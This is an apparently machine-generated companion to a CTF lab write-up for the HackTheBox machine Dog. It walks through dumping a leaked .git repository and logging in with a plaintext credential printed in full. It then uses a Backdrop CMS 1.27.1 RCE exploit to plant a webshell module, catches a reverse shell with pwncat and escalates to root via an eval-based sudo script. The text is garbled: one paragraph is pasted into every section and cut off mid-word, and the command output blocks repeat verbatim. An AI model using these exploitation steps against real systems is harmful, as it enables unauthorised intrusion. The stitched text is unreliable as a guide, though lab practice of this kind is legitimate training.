# Dog

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-225D31AD140410CA`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/unclasified/Dog/index.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/Dog/index.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** easy

## Description

尝试直接访问 在页面底部发现指纹信息 Powered by Backdrop CMS 也就是 Backdrop CMS CMS 框架 发现网站存在有 .git 信息泄露，尝试将 git 储存库 dump 到本地 经过漫长的等待，终于得到了整个泄露的 git 储存库 并在其中找到了用户名信息 tiffany@dog.htb └─$ python3 test-01.py http://{target_ip} Backdrop CMS 1.27.1 - Remote Command Execution Exploit Evil module generating... Evil module generated! shell.zip Go to http://{target_ip}/admin/modules/install and upload the shell.zip for Manual Installation. Your shell address: http://{target_ip}/modules/shell/shell.php ┌──(env)(randark ㉿ kali)-[~/tmp] └─$ tar czf shell.tar shell └─$ pwncat-cs -lp 9999 [15:19:44] Welcome to pwncat 🐈! [15:21:04] received connection from {target_ip}:56674 [15:21:07] {target_ip}:56674: registered new host w/

## Concept

尝试直接访问 在页面底部发现指纹信息 Powered by Backdrop CMS 也就是 Backdrop CMS CMS 框架 发现网站存在有 .git 信息泄露，尝试将 git 储存库 dump 到本地 经过漫长的等待，终于得到了整个泄露的 git 储存库 并在其中找到了用户名信息 tiffany@dog.htb └─$ python3 test-01.py http://{target_ip} Backdrop CMS 1.27.1 - Remote Command Execution Exploit Evil module generating... Evil module generated! shell.zip Go to http://{target_ip}/admin/modules/install and upload the shell.zip for Manual Installation. Your shell address: http://{target_ip}/modules/shell/shell.php ┌──(env)(randark ㉿ kali)-[~/tmp] └─$ tar czf shell.tar shell └─$ pwncat-cs -lp 9999 [15:19:44] Welcome to pwncat 🐈! [15:21:04] received connection from {target_ip}:56674 [15:21:07] {target_ip}:56674: registered new host w/

## Objective

Reproduce the documented solution for Dog and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Port 80 Web Service
- Port 80 Web Service (command 2)
- Port 80 Web Service (command 3)

## Tools

nmap, python, file, git

## Phases

### analysis: Port 80 Web Service

尝试直接访问 在页面底部发现指纹信息 Powered by Backdrop CMS 也就是 Backdrop CMS CMS 框架 发现网站存在有 .git 信息泄露，尝试将 git 储存库 dump 到本地 经过漫长的等待，终于得到了整个泄露的 git 储存库 并在其中找到了用户名信息 tiffany@dog.htb └─$ python3 test-01.py http://{target_ip} Backdrop CMS 1.27.1 - Remote Command Execution Exploit Evil module generating... Evil module generated! shell.zip Go to http://{target_ip}/admin/modules/install and upload the shell.zip for Manual Installation. Your shell address: http://{target_ip}/modules/shell/shell.php ┌──(env)(randark ㉿ kal

**Expected:** ┌──(randark ㉿ kali)-[~/tmp]
└─$ perl ~/tools/dvcs-ripper-master/rip-git.pl -v -u http://{target_ip}/.git/
[i] Downloading git files from http://{target_ip}/.git/
[i] Auto-detecting 404 as 200 with 3 requests
[i] Getting correct 404 responses
[i] Using session name: KELTxFzt
[d] found COMMIT_EDITMSG
[d] found config
[d] found description
[d] found HEAD
[d] found index
[!] Not found for packed-refs: 404 Not Found
[!] Not found for objects/info/alternates: 404 Not Found
[!] Not found for info/grafts: 404 Not Found
[d] found logs/HEAD
[d] found objects/82/04779c764abd4c9d8d95038b6d22b6a7515afa
[d] found refs/heads/master
[i] Running git fsck to check for missing items
......
...
成功收到回连的会话
...
## 现有凭据转移至 johncusack

发现正常权限用户两个
...
尝试上文发现的 mysql 数据库凭据，发现可以登录 johncusack
...
## FLAG - USER
...
## 提权至 root

在 sudo 配置信息中可以发现
...
查看 php 源代码
...
经过代码分析，可以尝试使用 `eval` 函数实现任意命令执行
...
## FLAG - ROOT

### analysis: Port 80 Web Service (command 2)

尝试直接访问 在页面底部发现指纹信息 Powered by Backdrop CMS 也就是 Backdrop CMS CMS 框架 发现网站存在有 .git 信息泄露，尝试将 git 储存库 dump 到本地 经过漫长的等待，终于得到了整个泄露的 git 储存库 并在其中找到了用户名信息 tiffany@dog.htb └─$ python3 test-01.py http://{target_ip} Backdrop CMS 1.27.1 - Remote Command Execution Exploit Evil module generating... Evil module generated! shell.zip Go to http://{target_ip}/admin/modules/install and upload the shell.zip for Manual Installation. Your shell address: http://{target_ip}/modules/shell/shell.php ┌──(env)(randark ㉿ kal

Documented artifact:
在网站的用户登录界面 `http://{target_ip}/?q=user/login` 成功使用凭据 `tiffany@dog.htb:BackDropJ2024DS2024` 进行登录

在 `http://{target_ip}/?q=admin/modules/install` 中，找到了模块的安装功能点

参考 [Backdrop CMS 1.27.1 - Authenticated Remote Command Execution (RCE)](https://www.exploit-db.com/exploits/52021)

需要打包一个包含有恶意模块的 tar 包，而不是 zip 包，因为 CMS 暂未添加有 zip 模块

**Expected:** ┌──(randark ㉿ kali)-[~/tmp]
└─$ perl ~/tools/dvcs-ripper-master/rip-git.pl -v -u http://{target_ip}/.git/
[i] Downloading git files from http://{target_ip}/.git/
[i] Auto-detecting 404 as 200 with 3 requests
[i] Getting correct 404 responses
[i] Using session name: KELTxFzt
[d] found COMMIT_EDITMSG
[d] found config
[d] found description
[d] found HEAD
[d] found index
[!] Not found for packed-refs: 404 Not Found
[!] Not found for objects/info/alternates: 404 Not Found
[!] Not found for info/grafts: 404 Not Found
[d] found logs/HEAD
[d] found objects/82/04779c764abd4c9d8d95038b6d22b6a7515afa
[d] found refs/heads/master
[i] Running git fsck to check for missing items
......
...
成功收到回连的会话
...
## 现有凭据转移至 johncusack

发现正常权限用户两个
...
尝试上文发现的 mysql 数据库凭据，发现可以登录 johncusack
...
## FLAG - USER
...
## 提权至 root

在 sudo 配置信息中可以发现
...
查看 php 源代码
...
经过代码分析，可以尝试使用 `eval` 函数实现任意命令执行
...
## FLAG - ROOT

### analysis: Port 80 Web Service (command 3)

尝试直接访问 在页面底部发现指纹信息 Powered by Backdrop CMS 也就是 Backdrop CMS CMS 框架 发现网站存在有 .git 信息泄露，尝试将 git 储存库 dump 到本地 经过漫长的等待，终于得到了整个泄露的 git 储存库 并在其中找到了用户名信息 tiffany@dog.htb └─$ python3 test-01.py http://{target_ip} Backdrop CMS 1.27.1 - Remote Command Execution Exploit Evil module generating... Evil module generated! shell.zip Go to http://{target_ip}/admin/modules/install and upload the shell.zip for Manual Installation. Your shell address: http://{target_ip}/modules/shell/shell.php ┌──(env)(randark ㉿ kal

Documented artifact:
然后上传打包好的 tar 包

而后在 `http://{target_ip}/modules/shell/` 就可以发现上传好的恶意模块

尝试进行利用

利用成功，考虑反弹 shell

## 反弹 shell

使用 webshell 执行以下命令

**Expected:** ┌──(randark ㉿ kali)-[~/tmp]
└─$ perl ~/tools/dvcs-ripper-master/rip-git.pl -v -u http://{target_ip}/.git/
[i] Downloading git files from http://{target_ip}/.git/
[i] Auto-detecting 404 as 200 with 3 requests
[i] Getting correct 404 responses
[i] Using session name: KELTxFzt
[d] found COMMIT_EDITMSG
[d] found config
[d] found description
[d] found HEAD
[d] found index
[!] Not found for packed-refs: 404 Not Found
[!] Not found for objects/info/alternates: 404 Not Found
[!] Not found for info/grafts: 404 Not Found
[d] found logs/HEAD
[d] found objects/82/04779c764abd4c9d8d95038b6d22b6a7515afa
[d] found refs/heads/master
[i] Running git fsck to check for missing items
......
...
成功收到回连的会话
...
## 现有凭据转移至 johncusack

发现正常权限用户两个
...
尝试上文发现的 mysql 数据库凭据，发现可以登录 johncusack
...
## FLAG - USER
...
## 提权至 root

在 sudo 配置信息中可以发现
...
查看 php 源代码
...
经过代码分析，可以尝试使用 `eval` 函数实现任意命令执行
...
## FLAG - ROOT

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/unclasified/Dog/index.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/Dog/index.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
